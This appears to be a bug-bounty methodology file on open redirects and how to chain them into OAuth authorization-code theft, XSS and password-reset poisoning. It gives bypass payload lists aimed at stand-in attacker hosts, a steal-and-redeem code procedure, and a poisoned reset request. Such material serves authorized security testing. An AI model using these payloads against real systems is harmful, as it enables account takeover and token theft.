---
name: bb-open-redirect
description: "Redirect bypass: allowlist and regex evasion, escalation into token theft."
---

# Open Redirect — Bug Bounty Skill

## Overview

An open redirect occurs when an application incorporates user-controllable data into the target of a
redirect without validating it. The victim clicks a link on the trusted domain and lands on the
attacker's site. In isolation it is rated low — phishing under a trusted name — and most hunters
report it that way and move on.

**The operating principle of this class: an open redirect is never "just" an open redirect.** It is a
doorway. Its real value is almost always as a *component* of a larger chain, and the same parameter
frequently yields three or four different bugs if you keep going. The findings that pay:

- **OAuth / OIDC authorization-code theft.** If a `redirect_uri` can be manipulated, the authorization
  code or token is delivered to the attacker. This is the classic and most valuable chain:
  `open redirect → authorization code → account takeover`.
- **Filter bypass for another vulnerability.** An allow-listed `redirect_uri` can be used to launder a
  URL that SSRF or an allow-list would otherwise reject: the provider sees the allowed host and the
  allowed host redirects onward.
- **Escalation into XSS.** A redirect sink that renders the value, or a `javascript:` target, turns a
  redirect into script execution — and if the sink is on a sensitive flow, into session theft.
- **Host-header and port-poisoning chains.** An open redirect plus host-header control has produced
  one-click account takeover on real programs.
- **Trust-boundary laundering for phishing.** The victim sees the trusted domain and a legitimate
  consent screen, which is precisely why programs discount it — and why the chain matters more.

### The parameter vocabulary

The same feature has a hundred names. Grep a target's URL corpus for all of them:

```bash
grep -Ei '(\?|&)(redirect|redirecturl|redirect_uri|return|returnurl|return_uri|url=|next|nexturl|dest|destination|goto|jump|continue|continueurl|forward|forwardurl|target|out|path|view|r=|u=|domain|service|callback|callbackurl|returnto|post_logout_redirect_uri|RelayState)' urls.txt
```

Common carriers: `redirect_uri`, `redirect_url`, `returnUrl`, `returnTo`, `next`, `callbackUrl`,
`continue`, `dest`, `destination`, `goto`, `forward`, `target`, `r`, `u`, `out`, `view`, `RelayState`,
`post_logout_redirect_uri`, `logout_redirect`. Also watch for a redirect that happens *after* login
or logout, and for ones that only fire on an error path.

## Techniques & Methodology

### 1. Find the sink in the source, not only by guessing parameters

Redirect parameters are reachable by guessing, but the *browser* is the better source of truth. Read
the JavaScript bundles for anything that consumes a URL parameter and passes it straight to
`location.assign`, `location.replace`, `location.href`, or `window.open`. Error-page components are a
common offender: a verified case found the sink in an error-page component while reading bundles
specifically for open-redirect sinks. Server-side redirects (`302` with an attacker-influenced
`Location`) are the other half — watch the response headers, not just the client code.

### 2. Confirm the redirect, then immediately ask what is behind it

Once a parameter redirects to your domain, do not stop. Ask, in order:

- Can I make it render rather than redirect? Inject a quote or a tag and see whether the value reaches
  the page.
- Can I make it reach a `javascript:` or `data:` target?
- Does this parameter appear in an OAuth, SSO or callback flow — i.e. is it a `redirect_uri`?
- Is the redirect destination used elsewhere, such as in a password-reset link or an email body?
- Does the target honour `?next=` and then start a **fresh session** (a re-authentication prompt)?
  A verified escalation found endpoints forcing a new session while accepting `?next=/some/path`;
  combining that with a conditional response made a near-zero-miss account-takeover exploit, because
  the victim is asked for their password on a page you control the destination of.

### 3. Work the OAuth `redirect_uri` — this is where the money is

The chain: intercept the authorization request and modify the `redirect_uri`. If the provider's
validation is loose, the **authorization code or token is sent to the attacker**.

Steal the code, then redeem it:

1. Get the victim to click a link whose manipulated `redirect_uri` points partly toward your server
   (directly, or through an open redirect on the trusted domain).
2. Capture the leaked authorization `code` from your logs.
3. **Quickly submit that code to the real application's legitimate callback URL** before it expires.
   A verified report used exactly this to intercept an OAuth code and gain access to a linked
   account.

The classic "validator sees one host, browser goes to another" construction:

```
redirect_uri=https://victim.com/redirect?url=attacker.com
```

The provider validates `victim.com` (allowed, because it *is* allowed) and the allowed host then
redirects to `attacker.com`. Any open redirect on a legitimately allow-listed origin is therefore an
OAuth code-exfiltration primitive.

### 4. Bypass the redirect validation

Validation is usually a prefix/suffix/contains check on the host. The bypasses, worth trying in
order:

```
https://evil.com                                  # baseline
https://target.com@evil.com                       # userinfo: host is evil.com
https://target.com.evil.com                       # suffix match on "target.com"
https://evil-target.com                           # prefix/substring
https://target.com/../evil.com
//evil.com                                        # protocol-relative
////evil.com
////////evil.com                                  # extra slashes -> parser normalisation
\\evil.com                                        # backslash
https:evil.com
https:/evil.com                                   # one slash
https:///evil.com
https://evil.com%23.target.com
https://evil.com?.target.com
https://evil.com#.target.com
https://target.com%00.evil.com
/\evil.com
/%09/evil.com
```

A verified GitHub finding: inserting `evil.com` alone redirected to `https://github.com/evil.com`,
showing validation was active — but a URL-parsing edge case slipped past the validator while the
browser still interpreted the value as external. The lesson: **the validator and the browser are
different parsers**, and the bypass lives in the gap between them.

### 5. Escalate the redirect into XSS

When tags are filtered from the parameter, the redirect target itself is still an execution surface.
Two routes:

- **`javascript:` URI.** If the sink is a client-side navigation that accepts a scheme, `javascript:`
  executes in the origin. Test `javascript:alert(document.cookie)`, and the commented variant
  `javascript:alert();//` where the app appends a path.
- **A partial-render flow.** A verified case: injecting `'` into `redirect_uri` in two flows produced
  a `/404`, but in a **third** flow the page still rendered and the object broke — signal that the
  value reached the DOM. That is where the XSS lives. Test *every* flow that consumes the parameter,
  not just the one you found first.

Then chain it: `Open Redirect → Reflected XSS → Session Hijacking → Account Takeover`. If the session
cookie is `HttpOnly`, do not stop — pivot to stealing something else (a non-`HttpOnly` token, a CSRF
token, or performing an authenticated action from the XSS context) so the HttpOnly attribute does not
end the chain.

### 6. Pair with host-header and port poisoning

A verified chain on a real target used **open redirect plus port poisoning** with host-header
poisoning for one-click account takeover. The mechanism to look for:

```http
POST /api/User/Password/Reset HTTP/1.1
Host: admin.example.com

{
  "email":"victim@mail.com",
  "hostName":"https://www.example.com/signin-oidc?returnUrl=https://*.oast.pro",
  "countryCode":"nl",
  "languageCode":"en"
}
```

When a reset or authentication email is built from a client-supplied host or a `returnUrl`, the link
in the victim's inbox can be pointed at the attacker. The open redirect is what lets a *validated*
host still end up at the attacker's URL:

```
https://www.example.com/signin-oidc?returnUrl=javascript:alert();//
```

### 7. Check whether the redirect leaks the token in a way you can consume

Sometimes the redirect itself is fine but the URL it redirects *to* carries a token in the query
string, and the destination is attacker-controlled — or the token leaks via the `Referer` header to
a third party on the landing page. Both are the same finding framed as a leak rather than a redirect.

## Payload / Script Library

The ninja-slash and parser-confusion set, which bypasses many normalising validators:

```
https://mytarget.com/sign-in?callbackUrl=////////evil.com
https://example.xyz/sign-in?callbackUrl=https://example.xyz@evil.com
```

Simple `next`/`returnUrl` carriers:

```
https://target.com/?next=https://evil.com
https://safesearch.target.com/?next=https://evil.com
```

JavaScript-scheme escalation:

```
javascript:alert(document.cookie)
?s=javascript:alert();//
https://www.example.com/signin-oidc?returnUrl=javascript:alert();//
```

OAuth `redirect_uri` manipulation — before and after:

```
# legitimate
...&redirect_uri=https://app.redacted.com/auth/oauthCallback&client_id=4jivia3ebm9mbpcj22i2n29pdi

# attacker-controlled
...&redirect_uri=https://attackersite.com/auth/oauthCallback&client_id=4jivia3ebm9mbpcj22i2n29pdi
```

Chaining an allow-listed host into the attacker's server (the validator sees `victim.com`, the
browser ends at `attacker.com`):

```
redirect_uri=https://victim.com/redirect?url=attacker.com
```

OAuth `redirect_uri` bypass shapes:

```
redirect_uri=https://attacker.target.com           # subdomain you control in the allow-list
redirect_uri=https://target.com/callback/../attacker
redirect_uri=https://target.com@attacker.com       # userinfo
redirect_uri=https://target.com.attacker.com
redirect_uri=https://target.com%2f@attacker.com
redirect_uri=https://target.com\@attacker.com
```

Host/port-poisoned reset request, where the email link is attacker-influenced:

```http
POST /api/User/Password/Reset HTTP/1.1
Host: admin.example.com

{
  "email":"victim@mail.com",
  "hostName":"https://www.example.com/signin-oidc?returnUrl=https://*.oast.pro",
  "countryCode":"nl",
  "languageCode":"en"
}
```

Multi-step flow where the parameter is reflected at each hop (useful for finding the render sink):

```
1. GET  /password/forgot?client_id=...&response_type=code&redirect_uri=https://account.redacted.com/api/login-redirect
        -> 200 OK, all params reflected in the response
2. POST /password/forgot   (client_id, redirect_uri, response_type, tenantId, email)
        -> 302 Found, redirect to step 3
3. GET  /password/sent?client_id=...&redirect_uri=...&response_type=code&tenantId=...
        -> 200 OK, all params reflected in the response
```

Enumerating redirect-shaped parameters across a URL corpus:

```bash
grep -Ei '(\?|&)(redirect|redirecturl|redirect_uri|return|returnurl|return_uri|url=|next|nexturl|dest|destination|goto|jump|continue|continueurl|forward|forwardurl|target|out|path|view|r=|u=|domain|service|callback|callbackurl|returnto|post_logout_redirect_uri|RelayState)' urls.txt
```

## Tools

- **Burp Suite** — intercept the flow and edit the parameter in place; `Repeater` for the bypass
  matrix; the `Location` header in the response is the confirmation.
- **A browser with DevTools** — redirects are a *browser* behaviour. The final URL after the chain
  completes is the only proof that matters, and `curl` will not show you the browser's parser
  interpretation.
- **nuclei with redirect templates** — a fast sweep for technology-specific redirect bugs across a
  scope, useful for finding candidates before manual work. Note that some programs (notably Google
  VRP) do not accept open redirects on their own, so a scanner hit there may be unpayable without a
  chain.
- **`grep` over a URL corpus** — the parameter-vocabulary pattern above is the single highest-yield
  discovery step and needs no tooling beyond a shell.
- **Your own listener / oast** — to receive the authorization code, the token, or the redirect.
- **The applications' JS bundles** — grep them for `location.assign`, `location.replace`,
  `location.href` and `window.open` to find client-side sinks that parameter guessing misses.

## Testing Checklist

- [ ] Grep the URL corpus for the full redirect-parameter vocabulary.
- [ ] Grep JS bundles for `location.assign` / `location.replace` / `location.href` / `window.open`.
- [ ] Test each candidate parameter with a plain external URL to confirm the redirect.
- [ ] Run the full validation-bypass matrix (`@`, suffix, prefix, slashes, backslash, scheme forms).
- [ ] Try the value with a path appended, and with a query/fragment, to reach the parser gap.
- [ ] Test `javascript:` and `data:` targets for escalation to XSS.
- [ ] Inject `'` and tags into every flow that consumes the parameter; find the one that renders.
- [ ] Check whether the parameter is a `redirect_uri` in an OAuth/OIDC/SSO flow.
- [ ] If it is, attempt to capture an authorization code and redeem it at the real callback.
- [ ] Test whether an allow-listed host's own open redirect can launder a blocked `redirect_uri`.
- [ ] Test `post_logout_redirect_uri` and logout flows, not just login.
- [ ] Test password-reset and email-verification links for client-supplied host or `returnUrl`.
- [ ] Check host-header and port-poisoning interactions on reset/OIDC endpoints.
- [ ] Look for a `?next=` that forces a fresh session (re-auth) and chain it.
- [ ] Check whether the landing URL leaks a token via `Referer` to a third-party resource.

## Notes & Edge Cases

- **A duplicate open redirect is still worth the two minutes.** These are frequently already reported
  and closed as duplicates, so expect it. The value is in the *chain*, which is usually not yet
  reported — a verified write-up recorded "Bug 1: Open Redirect (duplicate)" alongside a second,
  distinct URL-bypass open redirect.
- **Google and some other programs do not pay for open redirect alone.** If there is no OAuth login
  reachable on the domain or its subdomains, the redirect may be unpayable regardless of severity.
  Check whether a chain is available before investing.
- **The parameter may only redirect after authentication.** Test the flow end-to-end logged out and
  logged in; an authenticated-only redirect is a different (and often stronger) finding because the
  victim is already trusted.
- **A redirect that only allows your own subdomain is not yet exploitable** — unless you can take over
  that subdomain, or find an open redirect *on* it. Chain the two.
- **Validators and browsers disagree, and that gap is the bug.** `evil.com` being blocked tells you
  nothing about `////////evil.com` or `https://target.com@evil.com`. Test the parser edge cases
  individually; do not conclude "validated" from one blocked payload.
- **Watch the extra slashes.** `////evil.com` and `////////evil.com` are interpreted as
  protocol-relative by browsers but frequently pass a `contains("target.com")` or prefix check on the
  server. This is one of the most reliable bypasses.
- **`HttpOnly` does not end an XSS chain.** If the session cookie is protected, steal a different
  artefact or perform authenticated actions from the injected context instead — and say which you did.
- **Some flows render, some 404.** In a verified case two flows returned `/404` on a quote injection
  while a third rendered. Test every entry point into the same component; the sink is not uniform.
- **An open redirect on a shared marketing subdomain can be worse than on the main app** — a real
  report used a whitelisted marketing subdomain to steal auth tokens with a single click, because the
  OAuth policy trusted that subdomain.
- **Rate your finding honestly in the report and then show the chain.** Stating "P4 open redirect"
  invites an instant low rating; showing the authorization-code capture invites the correct one. Lead
  with the impact you demonstrated.
- **Sometimes the redirect is only a *filter bypass*, and that is its own report.** When it exists
  solely to launder a URL past an allow-list for SSRF or `redirect_uri`, describe it that way rather
  than as a phishing issue — the audience and the severity are different.
